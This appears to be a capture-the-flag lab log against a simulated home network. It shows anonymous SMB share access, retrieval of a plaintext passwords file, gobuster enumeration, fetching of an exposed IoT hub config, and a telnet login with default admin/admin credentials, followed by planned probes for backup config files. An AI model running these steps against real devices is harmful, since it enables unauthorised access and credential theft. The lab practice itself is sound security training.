	IPC$            IPC       IPC Service (Samba 4.22.11-Debian-4.22.11+dfsg-0+deb13u1)
	nobody          Disk      Home Directories
SMB1 disabled -- no workgroup available

## smbclient //10.137.0.12/family_docs -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Sep 19 20:55:50 2026
  ..                                  D        0  Sat Sep 19 20:55:50 2026
  README.txt                          N       51  Sat Sep 19 20:55:50 2026
  private                             D        0  Sat Sep 19 20:55:50 2026

		7669788 blocks of size 1024. 5783432 blocks available
smb: \> cat private
cat: command not found
smb: \> cd ./private\
smb: \private\> ls
  .                                   D        0  Sat Sep 19 20:55:50 2026
  ..                                  D        0  Sat Sep 19 20:55:50 2026
  passwords.txt                       N      166  Sat Sep 19 20:55:50 2026

		7669788 blocks of size 1024. 5783432 blocks available

## smb: \private\> get passwords.txt
getting file \private\passwords.txt of size 166 as passwords.txt (162,1 KiloBytes/sec) (average 162,1 KiloBytes/sec)

## cat passwords.txt
Household accounts (do not share!)
--------------------------------
wifi: HomeGate2000 / summer2019
nas_admin: admin / hydranas
smb_flag=L7FLAG{smb_gu3st_sh4re_l34k}

## gobuster dir -u http://10.137.0.13/api/ -w /usr/share/dirb/wordlists/common.txt -x json
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.137.0.13/api/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirb/wordlists/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              json
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/config.json          (Status: 200) [Size: 147]
Progress: 9228 / 9230 (99.98%)
===============================================================
Finished
===============================================================

## curl http://10.137.0.13/api/config.json
{
  "device": "SmartLink Home Hub",
  "mqtt_broker": "10.137.0.13:1883",
  "api_version": "1.4.2",
  "debug_key": "L7FLAG{sm4rt_hub_ap1_c0nf1g}"
}

## curl -s http://10.137.0.10:8200/rootDesc.xml
* For flag

## telnet 10.137.0.1
* admin / admin login
flag L7FLAG{telnet_d3fault_adm1n_pwn}

10.137.0.11 (frontdoor-cam — IP Camera)

10.137.0.12 (home-nas — Network Storage)

10.137.0.13 (home-hub — Automation Hub)

10.137.0.10 (livingroom-tv — the MiniDLNA / SSH host you already found)


## gobuster dir -u http://10.137.0.1/ -w /usr/share/dirb/wordlists/common.txt -x cfg

## curl -i -s http://10.137.0.1/backup.cfg

## gobuster dir -u http://10.137.0.11/ -w /usr/share/dirb/wordlists/common.txt -x ini

## curl -i -s http://10.137.0.11/system.ini

## 



